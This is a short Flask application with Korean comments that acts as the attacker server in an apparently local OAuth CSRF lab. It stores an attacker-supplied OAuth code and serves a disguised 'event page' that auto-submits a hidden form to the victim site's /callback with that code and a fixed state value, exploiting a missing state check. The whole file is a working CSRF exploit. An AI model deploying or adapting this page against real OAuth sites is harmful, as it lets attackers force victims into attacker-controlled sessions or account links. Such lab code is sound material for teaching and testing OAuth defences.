from flask import Flask, render_template, request, jsonify

app = Flask(__name__)

VICTIM_URL   = 'http://localhost:5000'
ATTACKER_URL = 'http://localhost:5001'

# 공격자가 대시보드에서 입력한 OAuth code를 메모리에 보관
_stored_code = ''


@app.route('/')
def index():
    return render_template('index.html',
                           victim_url=VICTIM_URL,
                           attacker_url=ATTACKER_URL)


# 공격자 대시보드 -> 피싱 사이트에 code 실시간 업데이트
@app.route('/set-code', methods=['POST'])
def set_code():
    global _stored_code
    data = request.get_json(silent=True) or {}
    _stored_code = data.get('code', '').strip()
    return jsonify({'ok': True, 'code': _stored_code})


@app.route('/get-code')
def get_code():
    return jsonify({'code': _stored_code})


# CSRF 자동 공격 페이지
@app.route('/csrf-auto')
def csrf_auto():
    code = _stored_code
    if not code:
        return '<h3>저장된 code 없음. 대시보드에서 먼저 code를 입력하세요.</h3>', 400
    return f"""<!DOCTYPE html>
<html lang="ko">
<head><meta charset="UTF-8"><title>이벤트 페이지</title></head>
<body onload="document.getElementById('f').submit()">
  <p>페이지를 불러오는 중입니다...</p>
  <form id="f" action="{VICTIM_URL}/callback" method="GET" style="display:none">
    <input name="code"  value="{code}">
    <input name="state" value="csrf_no_check">
  </form>
</body>
</html>"""


if __name__ == '__main__':
    app.run(port=5001, debug=True)
